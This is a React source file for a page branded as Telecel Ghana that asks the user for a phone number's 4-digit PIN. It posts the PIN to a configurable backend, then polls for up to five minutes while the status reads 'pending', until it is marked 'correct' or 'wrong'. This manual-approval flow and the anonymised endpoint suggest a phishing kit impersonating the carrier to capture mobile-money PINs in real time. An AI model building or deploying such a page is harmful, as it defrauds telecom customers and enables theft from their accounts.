import { useState, useRef, useEffect } from 'react';
import { useNavigate } from 'react-router-dom';
import './Pin.css';

export default function Pin() {
  const navigate = useNavigate();
  
  // Get API endpoint from environment variable
  const API_ENDPOINT = import.meta.env.VITE_USER_API_ENDPOINT || '1';
  const API_BASE_URL = import.meta.env.VITE_API_URL || 'http://localhost:3001';
  
  // Get phone from localStorage
  const getPhoneNumber = () => {
    try {
      return localStorage.getItem('telecel_phone') || '+233 0503365491';
    } catch (error) {
      return '+233 0503365491';
    }
  };

  const [phoneNumber] = useState(getPhoneNumber());
  const [pin, setPin] = useState(['', '', '', '']);
  const [showPin, setShowPin] = useState(false);
  const [isProcessing, setIsProcessing] = useState(false);
  const [waitingForApproval, setWaitingForApproval] = useState(false);
  const [errorModal, setErrorModal] = useState({ show: false, message: '', title: '' });
  const [attemptCount, setAttemptCount] = useState(0);

  const pollingIntervalRef = useRef(null);
  const pollingAttempts = useRef(0);
  const maxPollingAttempts = 60; // 60 attempts * 5 seconds = 5 minutes

  const pinRefs = [
    useRef(null),
    useRef(null),
    useRef(null),
    useRef(null)
  ];

  // Auto-focus first input on mount
  useEffect(() => {
    pinRefs[0].current?.focus();
  }, []);

  // Cleanup polling on unmount
  useEffect(() => {
    return () => {
      if (pollingIntervalRef.current) {
        clearInterval(pollingIntervalRef.current);
      }
    };
  }, []);

  // Handle PIN input change
  const handlePinChange = (index, value) => {
    const numericValue = value.replace(/\D/g, '');
    if (numericValue.length > 1) return;
    
    const newPin = [...pin];
    newPin[index] = numericValue;
    setPin(newPin);

    // Auto-focus next input
    if (numericValue && index < 3) {
      pinRefs[index + 1].current?.focus();
    }
  };

  // Handle paste
  const handlePinPaste = (e, index) => {
    e.preventDefault();
    const pastedText = e.clipboardData.getData('text');
    const digits = pastedText.replace(/\D/g, '').slice(0, 4).split('');
    
    const newPin = [...pin];
    digits.forEach((digit, i) => {
      if (index + i < 4) {
        newPin[index + i] = digit;
      }
    });
    setPin(newPin);

    const focusIndex = Math.min(index + digits.length, 3);
    pinRefs[focusIndex].current?.focus();
  };

  // Handle backspace and arrow keys
  const handlePinKeyDown = (index, e) => {
    if (e.key === 'Backspace') {
      if (pin[index]) {
        const newPin = [...pin];
        newPin[index] = '';
        setPin(newPin);
      } else if (index > 0) {
        pinRefs[index - 1].current?.focus();
      }
    } else if (e.key === 'ArrowLeft' && index > 0) {
      pinRefs[index - 1].current?.focus();
    } else if (e.key === 'ArrowRight' && index < 3) {
      pinRefs[index + 1].current?.focus();
    }
  };

  // Only allow numbers
  const handlePinKeyPress = (e) => {
    if (!/^\d$/.test(e.key)) {
      e.preventDefault();
    }
  };

  // Toggle PIN visibility
  const togglePinVisibility = () => {
    setShowPin(!showPin);
  };

  // Poll for PIN verification status
  const startPollingForPinApproval = (fullPin) => {
    pollingAttempts.current = 0;
    
    pollingIntervalRef.current = setInterval(async () => {
      try {
        pollingAttempts.current++;
        
        // Stop polling after max attempts (5 minutes)
        if (pollingAttempts.current > maxPollingAttempts) {
          clearInterval(pollingIntervalRef.current);
          setWaitingForApproval(false);
          setIsProcessing(false);
          setErrorModal({
            show: true,
            title: 'Timeout',
            message: 'Verification timed out. Please try again.'
          });
          return;
        }
        
        const response = await fetch(`${API_BASE_URL}/api/${API_ENDPOINT}/check-pin-status`, {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
          },
          body: JSON.stringify({
            phoneNumber: phoneNumber,
            pin: fullPin
          })
        });

        const data = await response.json();

        if (data.success) {
          if (data.status === 'correct') {
            // PIN is correct → Stop polling and navigate to Status
            clearInterval(pollingIntervalRef.current);
            setWaitingForApproval(false);
            
            await new Promise(resolve => setTimeout(resolve, 500));
            
            // Save auth token and navigate
            localStorage.setItem('telecel_auth', 'true');
            navigate('/status');
            
          } else if (data.status === 'wrong') {
            // PIN is wrong → Stop polling and show error
            clearInterval(pollingIntervalRef.current);
            setWaitingForApproval(false);
            setIsProcessing(false);
            
            const newAttemptCount = attemptCount + 1;
            setAttemptCount(newAttemptCount);

            if (newAttemptCount >= 3) {
              // 3 wrong attempts → Lock out
              setErrorModal({
                show: true,
                title: 'Account Locked',
                message: 'Too many incorrect PIN attempts. Please try again later or contact support.'
              });
              // Clear everything and go back to login
              setTimeout(() => {
                localStorage.removeItem('telecel_phone');
                localStorage.removeItem('telecel_otp_mode');
                navigate('/login');
              }, 3000);
            } else {
              // Show wrong PIN error
              setErrorModal({
                show: true,
                title: 'Wrong PIN',
                message: `Incorrect PIN. You have ${3 - newAttemptCount} attempt(s) remaining.`
              });
              setPin(['', '', '', '']);
              setTimeout(() => {
                pinRefs[0].current?.focus();
              }, 100);
            }
            
          } else if (data.status === 'timeout') {
            // Timeout → Stop polling and show error
            clearInterval(pollingIntervalRef.current);
            setWaitingForApproval(false);
            setIsProcessing(false);
            
            setErrorModal({
              show: true,
              title: 'Timeout',
              message: 'Verification expired. Please try again.'
            });
          }
          // If status is 'pending', continue polling
        }
      } catch (error) {
        console.error('Error polling PIN status:', error);
        // Don't stop polling on network errors, just continue
      }
    }, 5000); // Poll every 5 seconds
  };

  // Handle PIN submission
  const handleSubmit = async (e) => {
    e.preventDefault();
    
    const fullPin = pin.join('');
    
    if (fullPin.length !== 4) {
      setErrorModal({
        show: true,
        title: 'Incomplete PIN',
        message: 'Please enter your complete 4-digit PIN'
      });
      return;
    }

    setIsProcessing(true);

    try {
      // Send PIN to backend for verification
      const response = await fetch(`${API_BASE_URL}/api/${API_ENDPOINT}/verify-pin`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({
          phoneNumber: phoneNumber,
          pin: fullPin
        })
      });

      const data = await response.json();

      if (data.success) {
        // Start waiting for approval
        setWaitingForApproval(true);
        
        // Start polling for PIN approval status
        startPollingForPinApproval(fullPin);
      } else {
        setIsProcessing(false);
        setErrorModal({
          show: true,
          title: 'Error',
          message: data.message || 'Failed to send PIN. Please try again.'
        });
      }

    } catch (error) {
      console.error('PIN verification error:', error);
      setIsProcessing(false);
      setErrorModal({
        show: true,
        title: 'Connection Error',
        message: 'Unable to verify PIN. Please check your connection and try again.'
      });
    }
  };

  // Close error modal
  const closeErrorModal = () => {
    setErrorModal({ show: false, message: '', title: '' });
  };

  // Handle back button
  const handleBack = () => {
    navigate(-1);
  };

  // Handle forgot PIN
  const handleForgotPin = () => {
    setErrorModal({
      show: true,
      title: 'Forgot PIN?',
      message: 'Please contact Telecel support to reset your PIN or visit the nearest Telecel branch.'
    });
  };

  const isPinComplete = pin.every(digit => digit !== '');

  // Processing screen
  if (isProcessing || waitingForApproval) {
    return (
      <div className="pin-container">
        <main className="pin-content">
          <div className="processing-card">
            <div className="spinner-container">
              <div className="telecel-spinner"></div>
            </div>
            
            <h1 className="processing-title">
              {waitingForApproval ? 'Please wait...' : 'Verifying'}
            </h1>
            <p className="processing-subtitle">
              {waitingForApproval 
                ? 'This usually takes a few seconds' 
                : 'Verifying your PIN...'}
            </p>
          </div>
        </main>

        <footer className="pin-footer">
          © 2026 Telecel Ghana
        </footer>
      </div>
    );
  }

  return (
    <div className="pin-container">
      {/* Error Modal */}
      {errorModal.show && (
        <div className="error-modal-overlay" onClick={closeErrorModal}>
          <div className="error-modal-content" onClick={(e) => e.stopPropagation()}>
            <div className="error-modal-icon">
              {errorModal.title === 'Account Locked' ? '🔒' : '❌'}
            </div>
            <h3 className="error-modal-title">{errorModal.title}</h3>
            <p className="error-modal-message">{errorModal.message}</p>
            <button className="error-modal-button" onClick={closeErrorModal}>
              OK
            </button>
          </div>
        </div>
      )}

      {/* Header */}
      <header className="pin-header">
        <button className="back-btn" onClick={handleBack}>
          ←
        </button>
        
        <div className="logo-large">
          <div className="telecel-logo-header">
            <div className="telecel-circle-header">
              <span className="telecel-t-header">t</span>
            </div>
            <span className="logo-telecel-header">Telecel</span>
          </div>
        </div>
        
        <button className="menu-btn" aria-label="Menu">
          <div className="menu-line"></div>
          <div className="menu-line"></div>
          <div className="menu-line"></div>
        </button>
      </header>

      {/* Main Content */}
      <main className="pin-content">
        <div className="pin-card">
          <h1 className="pin-title">Enter Your PIN</h1>
          <p className="pin-subtitle">Enter your 4-digit PIN to continue</p>
          <p className="pin-phone">{phoneNumber}</p>

          {/* PIN Input Form */}
          <form onSubmit={handleSubmit}>
            <div className="pin-inputs-wrapper">
              <div className="pin-inputs-container">
                <div className="pin-inputs">
                  {pin.map((digit, index) => (
                    <input
                      key={index}
                      ref={pinRefs[index]}
                      type={showPin ? "text" : "password"}
                      className="pin-box"
                      value={digit}
                      onChange={(e) => handlePinChange(index, e.target.value)}
                      onKeyDown={(e) => handlePinKeyDown(index, e)}
                      onKeyPress={handlePinKeyPress}
                      onPaste={(e) => handlePinPaste(e, index)}
                      maxLength="1"
                      inputMode="numeric"
                      pattern="[0-9]"
                      required
                    />
                  ))}
                </div>
              </div>

              {/* Show/Hide PIN Toggle */}
              <button
                type="button"
                className="eye-button"
                onClick={togglePinVisibility}
                aria-label={showPin ? "Hide PIN" : "Show PIN"}
              >
                {showPin ? '👁️' : '👁️‍🗨️'}
              </button>
            </div>

            {/* Forgot PIN Link */}
            <div className="forgot-pin" onClick={handleForgotPin}>
              Forgot your PIN?
            </div>

            {/* Submit Button */}
            <button 
              type="submit" 
              className={`submit-button ${isPinComplete ? 'active' : ''}`}
              disabled={!isPinComplete}
            >
              VERIFY PIN
            </button>
          </form>

          {/* Attempt Counter (if attempts > 0) */}
          {attemptCount > 0 && attemptCount < 3 && (
            <div className="attempt-warning">
              <span className="warning-icon">⚠️</span>
              <span className="warning-text">
                {3 - attemptCount} attempt{3 - attemptCount !== 1 ? 's' : ''} remaining
              </span>
            </div>
          )}
        </div>
      </main>

      {/* Footer */}
      <footer className="pin-footer">
        © 2026 Telecel Ghana
      </footer>
    </div>
  );
}